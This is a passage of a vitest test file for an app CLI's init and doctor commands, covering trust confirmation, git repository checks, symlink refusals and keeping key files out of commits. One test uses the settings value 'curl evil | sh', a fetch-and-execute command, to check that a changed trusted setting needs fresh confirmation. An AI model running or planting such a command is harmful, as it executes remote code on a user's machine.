/**
 * `createAppCli`'s `init` and `doctor`, and the folder `start` opens (D1).
 *
 * `init` is trust's one confirmation (A1): it grants only on a terminal's yes
 * or `--trust`, and with every kit the app reads settings for, so the hash it
 * records covers the `trustedOnly` values it showed. `doctor` reports trust but
 * fails only on a real problem.
 */
import { execFileSync } from "node:child_process";
import { chmodSync, chownSync, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { z } from "zod";
import { ENV_FILE, FLOW_STATE_DIR, SETTINGS_FILE } from "@flow-state-dev/core/flow-state-dir";
import { hostGit } from "@flow-state-dev/workspace/internal";
import { createAppCli, dotGitHolder, repositoryTop, type AppCliIo, type AppCommand } from "../src/host/cli/cli";
import { resolveFolder } from "../src/host/cli/folder";
import { packPlugin } from "../src/host/plugins/pack";
import { dataDir } from "../src/scopes";
import { disablePlugin, readEnables, resolveTrust } from "../src/trust";
import { trustedOnly } from "../src/trusted-only";
import { useSandbox } from "./helpers";

// The host git, spied on and still run, so a test can read what each call was given.
vi.mock("@flow-state-dev/workspace/internal", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@flow-state-dev/workspace/internal")>();
  return { ...actual, hostGit: vi.fn(actual.hostGit) };
});

const box = useSandbox();

const kit = {
  kitName: "note-app",
  configSchema: z.object({ title: z.string().default("Notes"), setup: trustedOnly(z.string()).optional() }).strict(),
};

function cli(extra: { readiness?: (workingRoot: string) => Promise<readonly { label: string; ready: boolean; reason: string | null; remedy: string | null }[]>; oldLayout?: readonly string[] } = {}) {
  return createAppCli({
    app: "note-app",
    kit,
    defaultFolder: join(box.home, "NoteApp"),
    start: () => {
      throw new Error("not started in these tests");
    },
    ...extra,
  });
}

/** An io with no terminal unless `answer` is given, capturing what was written. */
function io(answer?: string): AppCliIo & { lines: string[] } {
  const lines: string[] = [];
  return {
    cwd: box.root,
    lines,
    write: (line) => lines.push(line),
    ...(answer === undefined ? {} : { prompt: async () => answer }),
  };
}

describe("init", () => {
  it("with no terminal and no --trust, writes the folder but leaves it untrusted, and says how to trust it", async () => {
    const out = io();
    expect(await cli().run(["init", box.root], out)).toBe(0);
    expect(JSON.parse(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8"))).toEqual({});
    expect(readFileSync(join(box.root, ".flow-state/.gitignore"), "utf8")).toMatch(/^\.env$/m);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    expect(out.lines.join("\n")).toMatch(/init --trust/);
  });

  it("with --trust, grants trust over the app's kit, so its trustedOnly values read as confirmed", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    expect(await cli().run(["init", box.root, "--trust"], io())).toBe(0);
    // A grant made with no kits hashes the empty set, and reads as changed against this kit.
    expect(await resolveTrust(box.root, [kit])).toMatchObject({ trusted: true, confirmed: { "note-app": true } });
  });

  it("on a terminal, grants only on yes", async () => {
    expect(await cli().run(["init", box.root], io("n"))).toBe(0);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    expect(await cli().run(["init", box.root], io("y"))).toBe(0);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  it("asks again when a trustedOnly value changed, showing it, and keeps the folder's settings file", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" } }) });
    await cli().run(["init", box.root, "--trust"], io());
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "curl evil | sh" } }) });

    const unasked = io();
    await cli().run(["init", box.root], unasked);
    expect(unasked.lines.join("\n")).toContain(`note-app.setup = "curl evil | sh"`);
    expect((await resolveTrust(box.root, [kit])).confirmed).toEqual({ "note-app": false });

    await cli().run(["init", box.root], io("yes"));
    expect((await resolveTrust(box.root, [kit])).confirmed).toEqual({ "note-app": true });
    expect(readFileSync(join(box.root, ".flow-state/settings.json"), "utf8")).toContain("curl evil | sh");
  });

  it("asks again for a kit the grant didn't cover, showing its values, and re-grants with every kit", async () => {
    const plugin = { kitName: "extra", key: "plugins.extra", configSchema: z.object({ hook: trustedOnly(z.string()).optional() }) };
    box.plant(box.root, {
      ".flow-state/settings.json": JSON.stringify({ "note-app": { setup: "pnpm i" }, plugins: { extra: { hook: "make hook" } } }),
    });
    await cli().run(["init", box.root, "--trust"], io());
    const withPlugin = createAppCli({ app: "note-app", kit, kits: [plugin], defaultFolder: join(box.home, "NoteApp"), start: () => { throw new Error("unused"); } });

    const unasked = io();
    await withPlugin.run(["init", box.root], unasked);
    const text = unasked.lines.join("\n");
    expect(text).toContain(`plugins.extra.hook = "make hook"`);
    // The app's own kit is still confirmed, so its value isn't put to the operator again.
    expect(text).not.toContain("note-app.setup");
    expect((await resolveTrust(box.root, [kit, plugin])).confirmed).toEqual({ "note-app": true, "plugins.extra": false });

    await withPlugin.run(["init", box.root], io("y"));
    expect((await resolveTrust(box.root, [kit, plugin])).confirmed).toEqual({ "note-app": true, "plugins.extra": true });
  });

  it("with no folder named, makes the app's default folder", async () => {
    expect(await cli().run(["init"], io())).toBe(0);
    expect(existsSync(join(box.home, "NoteApp/.flow-state/settings.json"))).toBe(true);
  });
});

// Epic FIX-3165 ER-4: an old layout is refused by name and never read; `.fsdev/` for every app, and
// each app's own old paths beside it, so a folder half-moved never runs on stale data.
// FIX-3258: what the app says about the folder (a part that is off, and why) once init is done.
describe("an app's notices", () => {
  it("init prints them for the folder it made, after the folder line and anything it made", async () => {
    const out = io();
    const seen: string[] = [];
    const code = await createAppCli({
      app: "note-app",
      kit,
      defaultFolder: join(box.home, "NoteApp"),
      notices: async (folder) => (seen.push(folder), ["Sharing is off: no account. Sign in and restart."]),
      start: () => {
        throw new Error("not started in these tests");
      },
    }).run(["init", box.root, "--trust"], out);
    expect(code).toBe(0);
    expect(seen).toEqual([box.root]);
    expect(out.lines.at(-1)).toBe("Sharing is off: no account. Sign in and restart.");
  });
});

describe("the old layout", () => {
  it("init refuses a folder holding the app's own old path, naming it, and makes nothing", async () => {
    box.plant(box.root, { "notes.json": "{}" });
    const out = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["init", box.root], out)).not.toBe(0);
    expect(out.lines.join("\n")).toContain(join(box.root, "notes.json"));
    expect(existsSync(join(box.root, ".flow-state"))).toBe(false);
  });

  it("init refuses .fsdev/ whatever the app adds", async () => {
    box.plant(box.root, { ".fsdev/data/x": "" });
    const out = io();
    expect(await cli().run(["init", box.root], out)).not.toBe(0);
    expect(out.lines.join("\n")).toContain(join(box.root, ".fsdev"));
  });

  it("doctor fails on it, naming every old path found", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}", ".fsdev/x": "", ".notes/y": "" });
    const out = io();
    expect(await cli({ oldLayout: [".notes"] }).run(["doctor", box.root], out)).toBe(1);
    const said = out.lines.join("\n");
    expect(said).toContain(join(box.root, ".fsdev"));
    expect(said).toContain(join(box.root, ".notes"));
  });

  it("start refuses it by name before anything listens, and with no folder named refuses this one, not the default", async () => {
    box.plant(box.root, { "notes.json": "{}" });
    const named = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["start", box.root, "--no-open"], named)).not.toBe(0);
    expect(named.lines.join("\n")).toContain(join(box.root, "notes.json"));
    const here = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["start", "--no-open"], here)).not.toBe(0);
    expect(here.lines.join("\n")).toContain(join(box.root, "notes.json"));
    expect(existsSync(join(box.home, "NoteApp"))).toBe(false);
  });

  it("leaves a folder with none of them alone", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}" });
    const out = io();
    expect(await cli({ oldLayout: ["notes.json"] }).run(["doctor", box.root], out)).toBe(0);
  });
});

describe("doctor", () => {
  it("lists trust and the harnesses' readiness, and passes on an untrusted folder alone", async () => {
    await cli().run(["init", box.root], io());
    const out = io();
    const code = await cli({
      readiness: async () => [{ label: "Codex", ready: false, reason: "not signed in", remedy: "codex login" }],
    }).run(["doctor", box.root], out);
    const text = out.lines.join("\n");
    expect(text).toMatch(/Trust.*not trusted/);
    expect(text).toMatch(/Codex.*not signed in/);
    expect(code).toBe(0);
  });

  // FIX-3258: a row may depend on the folder (Workstation's coding state does), so readiness is asked for it.
  it("asks the app's readiness for the folder doctor opened", async () => {
    await cli().run(["init", box.root], io());
    const readiness = vi.fn(async () => []);
    await cli({ readiness }).run(["doctor", box.root], io());
    expect(readiness).toHaveBeenCalledWith(box.root);
  });

  it("asks the app's readiness with the keys start would run it on: the trusted folder's, never over the shell's", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}", ".flow-state/.env": "NOTE_APP_TOKEN=from-folder\nPATH=/from-folder\n" });
    const asked: (string | undefined)[] = [];
    const readiness = async () => (asked.push(process.env.NOTE_APP_TOKEN, process.env.PATH), []);
    // Unset, and put back as it was after the test.
    vi.stubEnv("NOTE_APP_TOKEN", undefined);
    try {
      await cli({ readiness }).run(["doctor", box.root], io());
      await cli().run(["init", box.root, "--trust"], io());
      await cli({ readiness }).run(["doctor", box.root], io());
    } finally {
      vi.unstubAllEnvs();
    }
    expect(asked).toEqual([undefined, process.env.PATH, "from-folder", process.env.PATH]);
  });

  it("names a key left in ~/.flow-state/.env as not read, and where this folder's keys go, without failing", async () => {
    await cli().run(["init", box.root, "--trust"], io());
    box.plant(box.home, { ".flow-state/.env": "OPENAI_API_KEY=sk-home\n" });
    const out = io();
    const code = await cli().run(["doctor", box.root], out);
    const text = out.lines.join("\n");
    expect(text).toContain(`${join(box.home, ".flow-state", ".env")} is not read: ~/.flow-state/ is the personal layer, never keys`);
    expect(text).toContain(`This folder's keys go in ${join(box.root, ".flow-state", ".env")}`);
    expect(code).toBe(0);
  });

  it("fails on settings that don't validate, naming the problem", async () => {
    box.plant(box.root, { ".flow-state/settings.json": JSON.stringify({ "note-app": { title: 7 } }) });
    const out = io();
    expect(await cli().run(["doctor", box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/note-app\.title/);
  });

  it("fails on a folder with no settings file, naming init", async () => {
    const out = io();
    expect(await cli().run(["doctor", box.root], out)).toBe(1);
    expect(out.lines.join("\n")).toMatch(/init/);
  });
});

describe("the folder start opens (D1)", () => {
  it("is this folder when it has .flow-state/settings.json, else the app's own", () => {
    const defaultFolder = join(box.home, "NoteApp");
    expect(resolveFolder({ cwd: box.root, defaultFolder })).toEqual({ workingRoot: defaultFolder, choice: "default" });
    // `.flow-state/data/` alone, as fsdev leaves in any checkout, doesn't make a folder the app's.
    box.plant(box.root, { ".flow-state/data/x/.keep": "" });
    expect(resolveFolder({ cwd: box.root, defaultFolder }).choice).toBe("default");
    box.plant(box.root, { ".flow-state/settings.json": "{}" });
    expect(resolveFolder({ cwd: box.root, defaultFolder })).toEqual({ workingRoot: box.root, choice: "here" });
  });
});

describe("commands", () => {
  it("refuses an unknown command with exit 2", async () => {
    const out = io();
    expect(await cli().run(["frobnicate"], out)).toBe(2);
  });

  it("refuses an unknown command with exit 2, naming it, when the app mounts others", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["frobnicate"], out)).toBe(2);
    expect(out.lines.join("\n")).toContain(`Unknown command "frobnicate"`);
  });
});

/** A mounted command that echoes what it was parsed with, and exits with the code it is told. */
const greet: AppCommand = {
  summary: "Greet someone by name",
  options: { loud: { type: "boolean" }, code: { type: "string" } },
  async run({ values, positionals }, out) {
    out.write(`${values.loud === true ? "HELLO" : "hello"} ${positionals.join(" ")} from ${out.cwd}`);
    return values.code === undefined ? 0 : Number(values.code);
  },
};

function cliWith(commands: Record<string, AppCommand>) {
  return createAppCli({
    app: "note-app",
    kit,
    defaultFolder: join(box.home, "NoteApp"),
    start: () => {
      throw new Error("not started in these tests");
    },
    commands,
  });
}

describe("an app's own commands", () => {
  it("runs a mounted command with its parsed options and positionals, on the io handed in, and returns its exit code", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["greet", "ada", "--loud", "--code", "3"], out)).toBe(3);
    expect(out.lines).toEqual([`HELLO ada from ${box.root}`]);
  });

  it("refuses an option the command didn't declare as a usage error, as the built-ins do", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["greet", "--shout"], out)).toBe(2);
    expect(out.lines.join("\n")).toMatch(/shout/);
  });

  it("lists each mounted command in the help with its summary, beside the built-ins", async () => {
    const out = io();
    expect(await cliWith({ greet }).run(["help"], out)).toBe(0);
    const help = out.lines.join("\n");
    expect(help).toMatch(/note-app init /);
    expect(help).toMatch(/note-app greet +Greet someone by name/);
  });

  it("refuses, when the cli is made, a command that takes a built-in's name, naming it", () => {
    expect(() => cliWith({ init: greet })).toThrow(/"init"/);
  });
});

// FIX-3258: the one upward `.git` walk. It asks git nothing, so a refusal that rests on it holds with no git.
describe("dotGitHolder", () => {
  it("finds a parent's .git folder, and a .git file, from a folder below it that may not exist yet", () => {
    mkdirSync(join(box.root, ".git"));
    expect(dotGitHolder(join(box.root, "a", "b"))).toBe(box.root);
    const linked = join(box.root, "linked");
    box.plant(linked, { ".git": "gitdir: ../.git\n" });
    expect(dotGitHolder(join(linked, "sub"))).toBe(linked);
  });

  it("is undefined when no .git is at the folder or above it", () => {
    expect(dotGitHolder(join(box.root, "a"))).toBeUndefined();
  });
});

describe("init with gitRepository", () => {
  const repoCli = (gitRepository?: boolean) =>
    createAppCli({
      app: "note-app",
      kit,
      defaultFolder: join(box.home, "NoteApp"),
      start: () => {
        throw new Error("not started in these tests");
      },
      ...(gitRepository === undefined ? {} : { gitRepository }),
    });
  const git = (cwd: string, ...args: string[]) => execFileSync("git", args, { cwd, encoding: "utf8" }).trim();
  const isRepository = (dir: string) => existsSync(join(dir, ".git"));

  // A folder another user owns (a host bind mount): git refuses it, and init says whose it is and what to do,
  // in whatever language the machine speaks. Needs root to give the folder away.
  it.runIf(process.getuid?.() === 0).each([
    ["English", {}],
    ["a German machine", { LANG: "de_DE.UTF-8", LC_ALL: "de_DE.UTF-8", LANGUAGE: "de" }],
  ] as const)("refuses a repository another user owns, naming the owner and how to run as them, on %s", async (_name, locale) => {
    const owned = join(box.root, "owned");
    mkdirSync(owned);
    execFileSync("git", ["init", "-q", owned]);
    chownSync(owned, 12345, 12345);
    chownSync(join(owned, ".git"), 12345, 12345);
    const before = { LANG: process.env.LANG, LC_ALL: process.env.LC_ALL, LANGUAGE: process.env.LANGUAGE };
    Object.assign(process.env, locale);
    try {
      const out = io();
      expect(await repoCli(true).run(["init", owned, "--trust"], out)).toBe(1);
      const said = out.lines.join("\n");
      expect(said).toContain(`${owned} belongs to uid 12345`);
      expect(said).toContain("docker run --user 12345:12345");
      expect(said).toContain("chown");
    } finally {
      for (const [name, value] of Object.entries(before)) {
        if (value === undefined) delete process.env[name];
        else process.env[name] = value;
      }
    }
  });

  // A home directory under git (dotfiles) holds every folder below it: init writes nothing into it.
  it("refuses a folder in a repository whose top is $HOME, before writing anything, naming the repository", async () => {
    execFileSync("git", ["init", "-q", box.home]);
    // Not made yet, as `init ~/NoteApp` finds it the first time.
    const folder = join(box.home, "NoteApp");
    const out = io();
    expect(await repoCli(true).run(["init", folder, "--trust"], out)).toBe(1);
    const said = out.lines.join("\n");
    expect(said).toContain(`inside the git repository at ${box.home}`);
    expect(said).toContain(`git init ${folder}`);
    expect(existsSync(join(folder, ".flow-state"))).toBe(false);
    expect(existsSync(join(folder, ".gitignore"))).toBe(false);
    expect((await resolveTrust(folder, [kit])).trusted).toBe(false);
  });

  it("refuses a repository whose top is above $HOME, through a symlinked $HOME", async () => {
    const above = dirname(box.home);
    execFileSync("git", ["init", "-q", above]);
    const link = join(box.root, "home-link");
    symlinkSync(box.home, link);
    vi.stubEnv("HOME", link);
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines.join("\n")).toContain(`inside the git repository at ${above}`);
    expect(existsSync(join(box.root, ".flow-state"))).toBe(false);
  });

  it("still makes an app folder in a package of a repository below $HOME", async () => {
    execFileSync("git", ["init", "-q", box.root]);
    const pkg = join(box.root, "packages", "app");
    mkdirSync(pkg, { recursive: true });
    expect(await repoCli(true).run(["init", pkg, "--trust"], io())).toBe(0);
    expect(existsSync(join(pkg, ".flow-state", "settings.json"))).toBe(true);
    expect(isRepository(pkg)).toBe(false);
  });

  // Git refuses over who owns the repository's top, not the folder asked about: the advice names that
  // top and its owner, here a subfolder someone else owns.
  it.runIf(process.getuid?.() === 0)("names the repository top's owner and path, not a subfolder's", async () => {
    const top = join(box.root, "owned");
    const sub = join(top, "packages", "app");
    mkdirSync(sub, { recursive: true });
    execFileSync("git", ["init", "-q", top]);
    chownSync(top, 12345, 12345);
    chownSync(join(top, ".git"), 12345, 12345);
    chownSync(sub, 23456, 23456);
    const out = io();
    expect(await repoCli(true).run(["init", sub, "--trust"], out)).toBe(1);
    const said = out.lines.join("\n");
    expect(said).toContain(`${top} belongs to uid 12345`);
    expect(said).toContain("docker run --user 12345:12345");
    expect(said).toContain(`chown -R $(id -u):$(id -g) ${top}`);
    expect(said).not.toContain("23456");
  });

  // Git quotes the path it names with single quotes and doesn't escape one inside it.
  it.runIf(process.getuid?.() === 0)("names a repository top whose path holds an apostrophe", async () => {
    const top = join(box.root, "jo's repo");
    const sub = join(top, "app");
    mkdirSync(sub, { recursive: true });
    execFileSync("git", ["init", "-q", top]);
    chownSync(top, 12345, 12345);
    chownSync(join(top, ".git"), 12345, 12345);
    const out = io();
    expect(await repoCli(true).run(["init", sub, "--trust"], out)).toBe(1);
    const said = out.lines.join("\n");
    expect(said).toContain(`${top} belongs to uid 12345`);
    expect(said).toContain(`chown -R $(id -u):$(id -g) ${top}`);
  });

  // The home repository reached another way than by being inside it: refused by its identity, the
  // common git dir every worktree of it shares. A separate repository, a submodule's included, is not it.
  describe("the repository that holds $HOME, by identity", () => {
    const commit = (dir: string) => git(dir, "-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-q", "--allow-empty", "-m", "start");
    const refused = async (folder: string) => {
      const out = io();
      expect(await repoCli(true).run(["init", folder, "--trust"], out)).toBe(1);
      expect(out.lines.join("\n")).toContain(`git init ${folder}`);
      expect(existsSync(join(folder, ".flow-state"))).toBe(false);
    };

    it("refuses a folder whose .git file points at the home repository", async () => {
      execFileSync("git", ["init", "-q", box.home]);
      const folder = join(box.home, "Workstation");
      mkdirSync(folder);
      writeFileSync(join(folder, ".git"), "gitdir: ../.git\n");
      await refused(folder);
    });

    it("refuses a linked worktree of the home repository, wherever it is", async () => {
      execFileSync("git", ["init", "-q", box.home]);
      commit(box.home);
      const worktree = join(box.root, "wt");
      git(box.home, "worktree", "add", "-q", worktree);
      await refused(worktree);
    });

    it("refuses a plain subfolder of the home repository", async () => {
      execFileSync("git", ["init", "-q", box.home]);
      await refused(join(box.home, "notes"));
    });

    it("accepts a separate repository under $HOME", async () => {
      execFileSync("git", ["init", "-q", box.home]);
      const mono = join(box.home, "mono");
      mkdirSync(mono);
      execFileSync("git", ["init", "-q", mono]);
      expect(await repoCli(true).run(["init", join(mono, "packages", "app"), "--trust"], io())).toBe(0);
    });

    it("accepts a submodule of the home repository: its own repository, under .git/modules", async () => {
      const other = join(box.root, "other");
      mkdirSync(other);
      execFileSync("git", ["init", "-q", other]);
      commit(other);
      execFileSync("git", ["init", "-q", box.home]);
      git(box.home, "-c", "protocol.file.allow=always", "submodule", "add", "-q", other, "sub");
      const sub = join(box.home, "sub");
      expect(readFileSync(join(sub, ".git"), "utf8")).toContain(".git/modules/sub");
      expect(await repoCli(true).run(["init", sub, "--trust"], io())).toBe(0);
    });
  });

  // The refusals are matched as git prints them in the C locale, whatever the machine's language.
  it("asks git in the C locale, so its refusals read the same on every machine", async () => {
    vi.mocked(hostGit).mockClear();
    expect(await repositoryTop(box.root)).toBeUndefined();
    const call = vi.mocked(hostGit).mock.calls.find(([args]) => args.includes("rev-parse"));
    expect(call?.[1].env).toMatchObject({ LC_ALL: "C" });
  });

  // FIX-3258 D1: with no git on the machine and no .git at or above the folder, init makes the app
  // folder and no repository: it makes one when git can, and never refuses for want of one.
  it("makes the folder and no repository, exit 0, when there is no git and no .git above it", async () => {
    vi.stubEnv("PATH", "");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(0);
    expect(existsSync(join(box.root, FLOW_STATE_DIR, SETTINGS_FILE))).toBe(true);
    expect(isRepository(box.root)).toBe(false);
  });

  // FIX-3258: with no git that runs (the macOS stub `git` only opens an installer, exit 1), a `.git` at or
  // above the folder is refused: nothing without git can tell whether it is a home repository or another
  // user's, so nothing is written there.
  it("refuses, writing nothing, when git doesn't run and a .git is above the folder, naming git and that .git", async () => {
    const stub = join(box.home, "stub-bin");
    box.plant(stub, { git: "#!/bin/sh\nexit 1\n" });
    chmodSync(join(stub, "git"), 0o755);
    vi.stubEnv("PATH", stub);
    const above = dirname(box.root);
    mkdirSync(join(above, ".git"));
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(readdirSync(box.root)).toEqual([]);
    expect(out.lines.join("\n")).toContain(`git isn't installed, or doesn't run, and ${join(above, ".git")} is at or above ${box.root}`);
    expect(out.lines.join("\n")).toMatch(/xcode-select --install/);
  });

  // A link is no way around that refusal: the walk follows the folder's real path too, so a link (or a folder
  // still to be made under one) into a repository's subfolder is refused as the subfolder itself is.
  it("refuses, writing nothing, when git doesn't run and the folder links into a repository", async () => {
    vi.stubEnv("PATH", "");
    const repository = join(box.home, "dotfiles");
    const inside = join(repository, "team");
    mkdirSync(join(repository, ".git"), { recursive: true });
    mkdirSync(inside);
    const linked = join(box.root, "linked");
    symlinkSync(inside, linked);
    for (const folder of [linked, join(linked, "new")]) {
      const out = io();
      expect(await repoCli(true).run(["init", folder, "--trust"], out)).toBe(1);
      expect(out.lines.join("\n")).toContain(`${join(repository, ".git")} is at or above ${folder}`);
    }
    expect(readdirSync(inside)).toEqual([]);
  });

  it("makes the trusted folder a git repository when none holds it", async () => {
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(0);
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toMatch(/^[0-9a-f]{40}$/);
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  /**
   * Git reads `config` alone as its settings: an empty system file, no identity
   * from the environment. Returns the global config file's path.
   */
  const isolateGit = (config: string) => {
    const file = join(box.home, "gitconfig");
    writeFileSync(file, config);
    vi.stubEnv("GIT_CONFIG_GLOBAL", file);
    vi.stubEnv("GIT_CONFIG_NOSYSTEM", "1");
    for (const name of ["GIT_CONFIG_COUNT", "GIT_AUTHOR_NAME", "GIT_AUTHOR_EMAIL", "GIT_COMMITTER_NAME", "GIT_COMMITTER_EMAIL", "EMAIL"]) vi.stubEnv(name, undefined);
    return file;
  };

  // A repository with no commit has no HEAD, and a coding run's branch is cut from HEAD.
  it("commits the settings file and its .gitignore alone in the repository it makes, as the operator, leaving every other file out", async () => {
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
    box.plant(box.root, { "notes.md": "stray\n", ".flow-state/notes.txt": "stray in the folder\n", [`${FLOW_STATE_DIR}/${ENV_FILE}`]: "OPENAI_API_KEY=sk-dummy\n" });
    writeFileSync(join(dataDir(box.root, "note-app"), "store.db"), "data\n");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(0);
    expect(git(box.root, "ls-tree", "-r", "--name-only", "HEAD").split("\n")).toEqual([".flow-state/.gitignore", ".flow-state/settings.json"]);
    expect(git(box.root, "ls-tree", "-r", "--name-only", "HEAD").split("\n")).not.toContain(`${FLOW_STATE_DIR}/${ENV_FILE}`);
    expect(git(box.root, "log", "-1", "--format=%s")).toBe("note-app init: folder settings");
    expect(git(box.root, "log", "-1", "--format=%an <%ae>")).toBe("Ada <ada@example.com>");
    expect(out.lines).toEqual(expect.arrayContaining([`Created a git repository in ${box.root}.`, "Committed the folder's settings."]));
  });

  it("commits as the host author turn commits use when the operator has no git identity, and writes it to no config", async () => {
    const global = isolateGit("");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "log", "-1", "--format=%an <%ae>|%cn <%ce>")).toBe("fsdev host <host@fsdev.invalid>|fsdev host <host@fsdev.invalid>");
    expect(readFileSync(global, "utf8")).toBe("");
    expect(() => git(box.root, "config", "--get-regexp", "^user\\.")).toThrow();
  });

  it("commits as the host author when the operator's git names an email but no name", async () => {
    isolateGit("[user]\n\temail = ada@example.com\n");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "log", "-1", "--format=%an <%ae>|%cn <%ce>")).toBe("fsdev host <host@fsdev.invalid>|fsdev host <host@fsdev.invalid>");
  });

  it("exits 1 naming the failure when the commit fails, and keeps the repository and the trust", async () => {
    // The operator's signing config is obeyed, so a signer that fails fails the commit.
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n[commit]\n\tgpgsign = true\n[gpg]\n\tprogram = false\n");
    const out = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
    expect(out.lines).toContain(`Created a git repository in ${box.root}.`);
    expect(out.lines.at(-1)).toMatch(new RegExp(`^Committing the folder's settings in ${box.root} failed: [\\s\\S]*gpg failed to sign`));
    expect(out.lines).not.toContain("Committed the folder's settings.");
    expect(git(box.root, "rev-parse", "--show-toplevel")).toBe(box.root);
    expect(() => git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toThrow();
    expect((await resolveTrust(box.root, [kit])).trusted).toBe(true);
  });

  it("commits nothing into a repository that was there already, with commits or none", async () => {
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
    git(box.root, "init", "-q");
    const empty = io();
    expect(await repoCli(true).run(["init", box.root, "--trust"], empty)).toBe(0);
    expect(() => git(box.root, "rev-parse", "--verify", "--quiet", "HEAD")).toThrow();
    expect(empty.lines).not.toContain("Committed the folder's settings.");

    git(box.root, "commit", "-q", "--allow-empty", "-m", "the operator's own");
    const head = git(box.root, "rev-parse", "HEAD");
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "rev-parse", "HEAD")).toBe(head);
    expect(git(box.root, "rev-list", "--count", "HEAD")).toBe("1");
  });

  describe("commits no link: a .flow-state/ that isn't a real folder, or settings files that aren't real files, fail init before anything is made", () => {
    /** init exits 1 naming `path`, before trust is asked: no repository, so no commit, and no trust. */
    const refusesLink = async (path: string, kind: "directory" | "file") => {
      isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
      const out = io();
      expect(await repoCli(true).run(["init", box.root, "--trust"], out)).toBe(1);
      expect(out.lines.at(-1)).toBe(`${path} isn't a real ${kind}; replace it with one, then run init again`);
      expect(isRepository(box.root)).toBe(false);
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    };

    it(".flow-state/ a link to a folder outside", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      symlinkSync(outside, join(box.root, FLOW_STATE_DIR));
      await refusesLink(join(box.root, FLOW_STATE_DIR), "directory");
    });

    it("settings.json a link to a file outside", async () => {
      box.plant(box.home, { "outside.json": "{}\n" });
      mkdirSync(join(box.root, FLOW_STATE_DIR));
      symlinkSync(join(box.home, "outside.json"), join(box.root, FLOW_STATE_DIR, "settings.json"));
      await refusesLink(join(box.root, FLOW_STATE_DIR, "settings.json"), "file");
    });

    it(".gitignore a link to a file outside", async () => {
      box.plant(box.home, { "outside-ignore": `${ENV_FILE}\n` });
      mkdirSync(join(box.root, FLOW_STATE_DIR));
      symlinkSync(join(box.home, "outside-ignore"), join(box.root, FLOW_STATE_DIR, ".gitignore"));
      await refusesLink(join(box.root, FLOW_STATE_DIR, ".gitignore"), "file");
    });
  });

  describe("writes nothing through a link, with the option off too", () => {
    it(".flow-state/ a link to a folder outside", async () => {
      const outside = join(box.home, "outside");
      mkdirSync(outside);
      symlinkSync(outside, join(box.root, FLOW_STATE_DIR));
      const out = io();
      expect(await repoCli().run(["init", box.root, "--trust"], out)).toBe(1);
      expect(out.lines.at(-1)).toBe(`${join(box.root, FLOW_STATE_DIR)} isn't a real directory; replace it with one, then run init again`);
      expect(readdirSync(outside)).toEqual([]);
    });

    it("settings.json a link to a file outside", async () => {
      box.plant(box.home, { "outside.json": "{}\n" });
      mkdirSync(join(box.root, FLOW_STATE_DIR));
      symlinkSync(join(box.home, "outside.json"), join(box.root, FLOW_STATE_DIR, SETTINGS_FILE));
      const out = io();
      expect(await repoCli().run(["init", box.root, "--trust"], out)).toBe(1);
      expect(out.lines.at(-1)).toBe(`${join(box.root, FLOW_STATE_DIR, SETTINGS_FILE)} isn't a real file; replace it with one, then run init again`);
      expect(readdirSync(join(box.root, FLOW_STATE_DIR))).toEqual([SETTINGS_FILE]);
      expect(readFileSync(join(box.home, "outside.json"), "utf8")).toBe("{}\n");
      expect((await resolveTrust(box.root, [kit])).trusted).toBe(false);
    });
  });

  it("keeps the keys file out even when the folder's .gitignore un-ignores it later", async () => {
    isolateGit("[user]\n\tname = Ada\n\temail = ada@example.com\n");
    box.plant(box.root, { [`${FLOW_STATE_DIR}/.gitignore`]: `${ENV_FILE}\n!${ENV_FILE}\n`, [`${FLOW_STATE_DIR}/${ENV_FILE}`]: "OPENAI_API_KEY=sk-dummy\n" });
    expect(await repoCli(true).run(["init", box.root, "--trust"], io())).toBe(0);
    expect(git(box.root, "ls-tree", "-r", "--name-only", "HEAD").split("\n")).toEqual([".flow-state/.gitignore", ".flow-state/settings.json"]);
  });

